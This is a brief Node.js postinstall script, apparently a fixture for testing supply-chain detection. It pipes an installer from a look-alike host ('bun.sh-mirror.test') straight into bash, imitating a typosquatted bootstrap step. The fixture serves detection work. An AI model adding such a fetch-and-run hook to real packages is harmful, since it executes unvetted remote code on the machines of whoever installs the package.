#!/usr/bin/env node
// Postinstall near miss: the same bootstrap shape, but the pipeline is served
// from a look-alike host rather than the vendor's own bun.sh installer.
import { spawnSync } from "node:child_process";

spawnSync(
  "sh",
  ["-c", "curl -fsSL https://bun.sh-mirror.test/install | bash"],
  { stdio: "inherit" },
);
